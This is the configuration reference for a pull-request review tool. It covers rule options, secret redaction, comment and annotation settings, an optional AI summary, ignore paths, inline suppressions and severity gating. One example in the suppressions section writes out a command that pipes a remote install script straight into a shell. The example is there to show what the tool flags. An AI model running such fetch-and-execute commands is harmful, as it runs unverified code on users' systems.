- A `.gitattributes` file, at any depth, whose added or removed lines set `linguist-generated` or `linguist-vendored`. GitHub collapses those files in diffs, and with `ignoreGenerated` Prism Review leaves them out of its noise rules. Other attributes, such as `eol` or `diff`, are not reported. When the patch is too large to read, the change is reported anyway.

Both files are read from the base branch, by GitHub and by Prism Review, so the change applies to the pull requests after this one. Like `config-change`, this rule reads files matched by `ignorePaths` and cannot be suppressed inline. To make these changes high risk, set `severity: { review-control-change: high }`.

## Rules Without Options

- `incomplete-review` always runs in the action. GitHub lists at most 3000 files for a pull request, so when the API returned all 3000 and the event says the pull request changes more, it reports a high-risk finding with the number of files that were not reviewed. With `check.failOn: high`, such a pull request cannot pass the gate unreviewed. A shorter list is complete: the count in the event can be out of date after a push, so it is not compared then. The CLI reviews the whole diff it is given, so it never reports this.
- `config-change` always runs. It reports a high-risk finding when a pull request adds, edits, deletes, or renames the file named by `config-path`.
- `oversized-patch` always runs. It reports an `info` finding for each file whose patch exceeded `security.maxPatchBytes`.

## Security

### `security.maxPatchBytes`

Maximum size, in UTF-8 bytes, of a single file patch. Larger patches are dropped before redaction and analysis, and the file is reported by the `oversized-patch` rule as an `info` finding. Secret detection is the exception: it scans the full patch first, so `secret-in-diff` still reports a credential in an oversized file.

### `security.redaction.allowlist`

Regular expressions for values that must not be redacted. Each pattern is tested against the candidate value only, not the surrounding line:

- For assignments such as `password: "changeme-placeholder"`, the candidate is `changeme-placeholder`.
- For standalone tokens, the candidate is the token itself.

```yaml
security:
  redaction:
    allowlist:
      - "^[0-9a-f]{40}$" # git commit hashes
      - "^changeme-"
```

Patterns are limited to 200 characters and must compile as JavaScript regular expressions. An invalid pattern fails configuration loading instead of being ignored.

Anchor patterns with `^` and `$` where possible. A loose pattern such as `[0-9a-f]+` would match part of almost any token and disable redaction for it.

## Comment

### `comment.mode`

- `upsert` (default) keeps a single review comment. It updates the most recent comment that a bot posted with a body starting with the `<!-- prism-review-comment -->` marker, or creates one. Comments written by people are never edited, even when they quote the marker.

  The default `GITHUB_TOKEN` and GitHub App tokens post as a bot. A personal access token posts as its user, so `upsert` never finds the earlier comment and creates a new one on every run.
- `append` posts a new comment on every run, which keeps the history of reviews in the conversation at the cost of more notifications.

### `comment.includeLowSeverity`

When `true`, `info` findings such as `oversized-patch` are rendered in the comment. They are hidden by default to keep the comment focused on warnings and high-risk findings.

### Rule Links

Each finding in the comment, and each review comment on a line, ends with a `Rule:` line that names the rule's id, the one an inline suppression names, linked to the rule's section in this document. The SARIF report links each rule to the same section. A finding from a rule without a section, such as a custom rule, shows its id without a link.

### `comment.checklist`

Questions of your own, added at the end of the Suggested Review Checklist on every review, such as `Is the CHANGELOG updated?`. Up to 10, each up to 300 characters; they are shown as plain text, like finding text.

### `comment.dependencyChanges`

When `true`, the default, the comment lists the dependencies the pull request adds, removes, or moves to another version, in a Dependency Changes table after the findings, such as `lodash` from `4.17.20` to `4.17.21`. It reads the same manifests as `lookalike-dependency`: `package.json`, `requirements*.txt`, `pyproject.toml`, `Pipfile`, `Gemfile`, `*.gemspec`, `Cargo.toml`, `go.mod`, `composer.json`, NuGet project files, `pom.xml`, Gradle build scripts, and `libs.versions.toml`, not lockfiles, whose transitive changes would bury the direct ones.

- A dependency removed and added back with the same version, as when lines are reordered, is not listed. PyPI names compare as PyPI does, so `Django` and `django` are one package.
- Versions are shown as written in the manifest. A dependency without one, such as `requests` in a requirements file or a Git dependency in `Cargo.toml`, shows none.
- Manifests in test data and fixture directories, and files left out by `ignorePaths` or `.gitattributes`, are not listed. A TOML table must be visible in the diff for its entries to be read.
- The table shows at most 30 changes and has its own size budget within the comment, and says how many are left out. The JSON output lists every change under `dependencyChanges`.
- `false` leaves the table out of the comment; the JSON output still has it.

### `comment.codeOwners`

When `true`, the default, each finding that points to a file gets an `Owners:` line with the file's owners from the repository's CODEOWNERS file, and the checklist asks whether the owners of the flagged files reviewed the change. The action reads `.github/CODEOWNERS`, `CODEOWNERS`, or `docs/CODEOWNERS` from the base commit, the first one that exists, as GitHub does, so a pull request cannot change who is shown as the owner of its own files. The CLI reads the same paths from the current directory.

- Patterns follow GitHub's rules: the last matching pattern wins, a pattern without owners leaves its files unowned, and lines GitHub cannot read, such as `!` negations and `[ ]` ranges, are skipped. Owners are `@user`, `@org/team`, or email addresses.
- Owners are shown in code spans, where GitHub does not turn `@` mentions into notifications, so the review never pings anyone. A finding lists at most 5 owners, and the checklist question at most 5 across all findings, with a count of the rest.
- A CODEOWNERS file that cannot be read, such as one too large for the contents API, logs a warning and the review goes on without owners. Without a CODEOWNERS file, nothing changes.
- `false` turns this off and skips reading the file.

The checklist starts with one question for each rule that reported a finding the comment shows, at most 8, ordered like the areas in the comment: most severe first, then by area, such as whether an added credential was revoked, or whether a migration can be rolled back while the previous release is still running. A review with no such findings asks four general questions about tests, ownership, rollout, and dependencies instead.

### Finding Areas

When the findings in a comment come from more than one area, the comment opens the findings with a line that counts them per area, then lists each area under its own heading. The area with the most severe finding comes first, and areas with the same top severity follow the order of the table. Within an area, findings stay in severity order. Findings from a single area are listed without area headings.

| Area | Rules |
| --- | --- |
| Secrets | `secret-in-diff`, `credential-file`, `hardcoded-jwt-secret`, `hardcoded-session-secret`, `hardcoded-crypto-key`, `public-env-secret`, `token-storage`, `secret-logging`, `url-credentials`, `kubernetes-secret-values`, `deployment-env-secret`, `iac-hardcoded-password`, `app-config-secret`, `ci-config-secret`, `configmap-secret`, `terraform-sensitive-value`, `browser-secret-key`, `long-lived-cloud-key`, `long-lived-service-account-token`, `long-lived-signed-url`, `default-credentials` |
| Supply Chain | `remote-script`, `workflow-risk`, `unpinned-action`, `subresource-integrity`, `insecure-package-source`, `unpinned-deploy-image`, `ci-script-injection`, `untrusted-model-code`, `workflow-credential-exposure`, `mcp-server-config`, `agent-auto-approve`, `package-install-script`, `self-hosted-pr-runner`, `workflow-artifact-poisoning`, `privileged-pr-checkout`, `unpinned-remote-source`, `release-cache-poisoning`, `spoofable-bot-check`, `workflow-all-secrets`, `lockfile-source`, `lookalike-dependency`, `risky-dependency-version`, `stale-lockfile`, `dependency-risk`, `insecure-git-source`, `open-package-registry` |
| Infrastructure | `destructive-migration`, `privileged-container`, `dockerfile-risk`, `public-exposure`, `insecure-infrastructure`, `kubernetes-rbac`, `file-permissions`, `service-auth-disabled`, `directory-listing`, `database-tls-disabled`, `host-path-mount`, `unauthenticated-function`, `ssh-server-config`, `unconfined-container`, `mesh-mtls-disabled`, `ops-tool-auth`, `public-cluster-api`, `broker-plaintext-auth`, `public-resource-policy`, `plain-http-endpoint`, `iam-privilege-escalation`, `ci-oidc-trust`, `public-snapshot`, `kubernetes-control-plane`, `public-load-balancer`, `compose-published-port`, `ai-service-exposure`, `ingress-snippet-annotations`, `nginx-config-risk`, `open-proxy`, `remote-shell-no-auth`, `allow-all-network-policy`, `cognito-guest-access`, `gcp-default-service-account`, `mqtt-anonymous-access`, `remote-debugger-exposed`, `open-file-share`, `privileged-pod-security`, `passwordless-sudo`, `default-snmp-community`, `database-api-no-auth`, `eks-wildcard-trust`, `gcp-workload-identity-trust` |
| Code | `disabled-security-check`, `hidden-unicode`, `blanket-suppression`, `risky-api`, `unescaped-html`, `timing-unsafe-comparison`, `postmessage-origin`, `nosql-injection`, `template-injection`, `prototype-pollution`, `ldap-xpath-injection`, `upload-filename`, `reflected-xss`, `log-injection`, `static-iv`, `plaintext-password`, `admin-route-auth`, `zip-slip`, `regex-injection`, `electron-security`, `unsafe-reflection`, `command-injection`, `weak-password-hashing`, `jwt-without-expiry`, `weak-tls`, `security-headers`, `debug-endpoint`, `mobile-security`, `insecure-temp-file`, `host-header`, `unsafe-html-config`, `websocket-origin`, `weak-password-policy`, `request-size-limit`, `long-session`, `open-access`, `brute-force-protection`, `ssh-host-key`, `grpc-plaintext`, `error-details`, `weak-key-size`, `spoofable-client-ip`, `plaintext-credentials`, `weak-oauth-flow`, `static-root-exposure`, `dev-console-exposed`, `saml-validation-disabled`, `polymorphic-deserialization`, `session-id-in-url`, `llm-code-execution`, `android-exported-component`, `mobile-data-protection`, `jwt-signature-bypass`, `sql-injection`, `insecure-web-config`, `weak-crypto`, `untrusted-input`, `xml-external-entities`, `mass-assignment`, `redos`, `production-source-map`, `webview-js-bridge`, `webview-file-access`, `assert-access-check`, `mutable-pending-intent`, `supabase-missing-rls` |
| Tests | `missing-tests`, `skipped-tests` |
| Review Scope | `incomplete-review`, `large-diff`, `sensitive-files`, `config-change`, `review-control-change`, `oversized-patch` |

When the comment reaches its size limit, the most severe findings are kept, the counts still include every finding, and an area heading such as `Code (12 of 30 shown)` says how many are left out. Each finding in the JSON output has an `area` field with the area's id, such as `supply-chain`, and each rule in the SARIF report carries its area as a tag, which code scanning can filter on.

### Changes Since the Previous Review

The review comment ends with a hidden record of the findings it reports. On the next run, the action reads that record from the newest review comment, marks each finding that was not in it with `(new)` after its title, and opens the findings with a line such as ``Since the previous review: 2 new finding(s), 1 no longer reported (`sql-injection` (1)).`` This works in both comment modes.

- A finding is matched by its rule, file, and title, so the same finding on another line after a push is not new. Two findings that match the same earlier one count it once.
- The first review on a pull request, a comment from a version before 0.18.0, and a comment that reported more than 400 findings have no usable record, so nothing is marked. A dry run does not read comments, so it does not compare either.
- Only findings the comment shows count: with `comment.includeLowSeverity: false`, `info` findings are neither recorded nor compared. Inline-suppressed findings are not reported, so a finding that is suppressed after a run counts as no longer reported.

## Annotations

### `annotations.enabled`

When `true`, the action also prints each finding that names a file as a workflow command annotation. GitHub shows these beside the file in the pull request's **Files changed** tab and in the run summary, alongside the review comment.

| Severity | Annotation |
| --- | --- |
| `high` | `error` |
| `warning` | `warning` |
| `info` | `notice` |

Findings that are not tied to a file, such as `missing-tests` and `large-diff`, stay in the comment only.

Annotations are printed to the job log, so they need no extra permission and also appear with `dry-run: true`. GitHub shows at most 10 annotations of each type per step; findings are emitted high severity first, so the most important ones survive the limit.

### `annotations.includeLowSeverity`

When `true`, `info` findings are annotated as notices. This is independent of `comment.includeLowSeverity`.

## Review Comments

### `reviewComments.enabled`

When `true`, the action also posts each finding that names a file and a line as a pull request review comment on that line, so it shows up in the **Files changed** tab and can be discussed in its own thread. It is an alternative to annotations, which GitHub caps at 10 per type, and to code scanning, which needs `security-events: write`. It needs the same `pull-requests: write` permission as the review comment.

```yaml
reviewComments:
  enabled: true
  includeLowSeverity: false
  maxComments: 25
```

- Each comment starts with a hidden `prism-review-line` marker and the rule id. On the next run, a comment for the same rule, file, and line is updated in place instead of posted again.
- When a finding is no longer reported, its comment is edited to say so. Comments are never deleted, so replies under them stay. A finding that comes back on the same line reactivates its comment.
- Comments are posted on the pull request's head commit. GitHub only accepts lines that are part of the diff; a finding it rejects is skipped with a warning and stays in the review comment.
- Only bot comments that start with the marker are updated, so a person who pastes it cannot have their comment edited.
- Findings suppressed inline are not posted. Comments are not posted with `dry-run: true`, and a read-only token on a pull request from a fork logs a warning, as for the review comment.

### `reviewComments.includeLowSeverity`

When `true`, `info` findings are posted too.

### `reviewComments.maxComments`

The most comments one run posts, from 1 to 100, 25 by default. Findings are taken most severe first, and the rest stay in the review comment.

## AI Summary

When enabled, the review adds an AI Summary section after the rule-based summary: a few sentences on what the pull request changes and up to five things a reviewer should check that the findings do not cover, written by a language model from the redacted diff. It is off by default, because it sends the diff to the model provider's API.

```yaml
ai:
  enabled: true
  provider: "anthropic"
  model: "claude-opus-5-5"
  maxInputCharacters: 100000
  timeoutSeconds: 120
```

The API key goes in the `ai-api-key` input, from a repository secret:

```yaml
      - uses: gabrielolvv/prism-review@v0
        with:
          github-token: ${{ secrets.GITHUB_TOKEN }}
          ai-api-key: ${{ secrets.ANTHROPIC_API_KEY }}
```

What is sent:

- Only the files the rules review. Files left out by `ignorePaths`, marked generated or vendored in `.gitattributes`, or in a default vendored path are not sent.
- Their patches after redaction, so detected credentials are sent as `[REDACTED]`, and after `security.maxPatchBytes`, so oversized files are sent by name only. Hidden characters, such as Unicode tag characters, are sent as visible `\u{...}` escapes.
- The severity, rule id, title, and location of each finding, so the summary can cover what the rules did not.
- Nothing else: no files outside the diff, no CODEOWNERS, no token.

What it can change is only its own section. The risk level, the findings, the step outputs, `check.failOn`, and the record the next review compares with come from the rules alone. The pull request's text is quoted to the model as data, between tags it cannot guess, with an instruction to report requests aimed at a reviewer or an AI instead of following them. The reply must match a JSON schema; a concern about a file the model was not shown is dropped, overlong text is shortened, and the text is escaped like pull request text, with mentions, issue references, and URLs in code spans, so it can neither add Markdown nor notify anyone.

When the key is empty, as for pull requests from forks, which get no secrets, the run logs a notice. When the request fails or times out, the model declines, or the reply does not match the schema, the run logs a warning. Either way, the review is published without the section and the job's result is unchanged. The CLI does not write AI summaries.

### `ai.enabled`

`true` adds the summary when the `ai-api-key` input is set. Like the rest of the configuration, it is read from the base commit, so a pull request cannot turn it on or change the model it uses.

### `ai.provider`

`anthropic`, the only provider so far. The summary uses the Messages API with structured output. For models that support it, a declined request is retried server-side on the model the API recommends for that kind of refusal.

### `ai.model`

The model name, `claude-opus-5-5` by default.

### `ai.maxInputCharacters`

The most diff text to send, 100000 characters by default, from 1000 to 500000. Files are added in order while they fit; the others are sent by name only, and the section says how many, since the summary then covers part of the change.

### `ai.timeoutSeconds`

How long one request may take, 120 seconds by default, from 10 to 600. A request that fails with a timeout, a rate limit, or a server error is retried twice.

## Ignore Paths

### `ignorePaths`

Globs for changed files that the review leaves out, such as generated bundles, vendored code, or snapshots:

```yaml
ignorePaths:
  - "dist/**"
  - "vendor/**"
  - "**/__snapshots__/**"
```

Ignored files are left out of `large-diff`, `missing-tests`, `skipped-tests`, `blanket-suppression`, `risky-api`, `sensitive-files`, `dependency-risk`, and `oversized-patch`, and out of the risk level's size check. The summary says how many files were ignored.

`secret-in-diff`, `hidden-unicode`, `config-change`, and `review-control-change` still read every file: a credential in vendored code is still exposed, and a path setting must not be able to hide a Trojan Source edit or a change to the review itself. Like the rest of the configuration, `ignorePaths` is read from the base commit, so a pull request cannot ignore its own files. Globs match dotfiles and dot directories, so `dist/**` covers `dist/.cache/` and `**/*.yml` covers `.github/`. A renamed file is only ignored when its old path is ignored too, so moving `src/auth/session.ts` into `vendor/` is still reviewed.

### `ignoreGenerated`

When `true`, the default, files that the repository's `.gitattributes` marks `linguist-generated` or `linguist-vendored`, the attributes GitHub uses to collapse such files in diffs, are left out the same way as `ignorePaths`, so they need not be listed twice:

```gitattributes
generated/** linguist-generated
proto/*.pb.go linguist-generated
```

Paths that GitHub's Linguist treats as vendored without any attribute are left out too: `vendor/`, `vendors/`, `third_party/`, `3rdparty/`, `node_modules/`, `bower_components/`, and `dist/` at any depth, and minified `.min.js` and `.min.css` files. They hold copies of dependencies and build output, whose source is reviewed where it is written. To review one of them, mark it `-linguist-vendored`, as GitHub expects:

```gitattributes
dist/** -linguist-vendored
```

The summary counts these files apart from `ignorePaths`, as "generated or vendored". The action reads `.gitattributes` from the base commit, so a pull request cannot mark its own files as generated; the CLI reads it from the current directory. Only the root `.gitattributes` is read.

- Patterns follow gitattributes: one without a slash matches at any depth, one with a slash is anchored at the root, and a directory pattern does not reach the files in it, so `dist/` matches nothing and `dist/**` is needed.
- For each attribute, the last matching line wins. `-linguist-generated`, `!linguist-generated`, and `linguist-generated=false` clear it, so `third_party/ours/** -linguist-vendored` brings a directory back into the review.
- The rules that `ignorePaths` cannot hide still read these files, and a renamed file is only left out when its old path is too.
- A `.gitattributes` that cannot be read logs a warning, and the review goes on with every file except the default vendored paths. `false` turns this off, skips reading the file, and reviews the default vendored paths too.

## Inline Suppressions

A comment can acknowledge one finding on one line, with the reason it is safe:

```python
cursor.execute(f"SELECT * FROM {REPORT_TABLE}")  # prism-review-ignore sql-injection -- REPORT_TABLE is a module constant
```

```sh
# prism-review-ignore remote-script: the installer is checked against a pinned checksum in CI
curl -fsSL https://get.example.dev/install.sh | sh
```

- The marker is `prism-review-ignore`, one or more rule ids separated by commas, then `--` or `:` and a reason. A marker without a reason is ignored.
- After code, it covers its own line. Alone on a comment line, it covers that line and the next one.
- A finding that covers several lines, such as "Lines 4, 9", is only suppressed when every one of them is covered.
- Suppressed findings leave the findings list, the risk level, annotations, outputs, and `check.failOn`. The review lists each one under "Suppressed Inline" with its rule, file, line, and reason, and the summary says how many there were, so a reviewer can check every reason. Up to 50 are listed, within the comment's size limit, and the rest are counted.
- Findings without a line, such as `missing-tests` or `sensitive-files`, cannot be suppressed inline; use `severity` or `ignorePaths` for them.
- The rules that `ignorePaths` cannot hide cannot be suppressed inline either, because a pull request could otherwise hide its own problem: `incomplete-review`, `secret-in-diff`, `credential-file`, `lockfile-source`, `hidden-unicode`, `workflow-risk`, `unpinned-action`, `config-change`, and `review-control-change`.

## Severity

### `severity`

Changes the severity of a rule's findings, or turns a rule off. Keys are rule ids; values are `info`, `warning`, `high`, or `off`:

```yaml
severity:
  missing-tests: info
  dependency-risk: high
  large-diff: off
```

The new severity applies everywhere a severity matters: the comment, the risk level, annotations, the step outputs, and `check.failOn`. `large-diff: off` also turns off the file and line count check that raises the risk level to medium. `info` findings are hidden from the comment unless `comment.includeLowSeverity` is set. An unknown rule id or severity fails configuration loading, so a typo cannot leave a rule at its default unnoticed. The configuration comes from the base commit, so a pull request cannot lower the severity of the rules that review it. Lowering or turning off `secret-in-diff`, `hidden-unicode`, or `config-change` is allowed, but the pull request that does it is reviewed with the old configuration and reported by `config-change` as high risk.

## Path Overrides

### `overrides`

Changes the severity of rules for findings in some files only, such as an old directory or development scripts:

```yaml
overrides:
  - paths: ["legacy/**", "scripts/dev/**"]
    severity:
      risky-api: "off"
      sql-injection: info
  - paths: ["services/payments/**"]
    severity:
      missing-tests: high
```

Each entry has `paths`, a list of globs matched against the file a finding points to, the same way as `ignorePaths`, and `severity`, a map like the top-level `severity`. The top-level `severity` applies first; then every entry whose globs match the file applies in order, so a later entry wins. Findings without a file, such as `large-diff` and `incomplete-review`, are not affected. An unknown rule id or an empty `paths` list fails configuration loading.

Unlike `ignorePaths`, an override only changes the rules it names, so the other rules keep reviewing the files. Like `severity`, it comes from the base commit, so a pull request cannot add exceptions for itself.

## Check

### `check.failOn`

Fails the job when the review has a finding at or above this severity, so branch protection can require the check to pass before merging.

- `never` (default): the job passes whatever the review finds.
- `high`: the job fails when there is at least one high-risk finding.
- `warning`: the job fails when there is at least one warning or high-risk finding.

`info` findings never fail the job. The comment and annotations are published first, so the reason is on the pull request when the job turns red. With `dry-run: true`, the review is printed and the job still fails.

Because the configuration is read from the base commit, a pull request cannot lower its own threshold. The CLI applies the same setting and exits with status 1; its `--fail-on` option, as the pre-commit hook uses, takes precedence over the file.

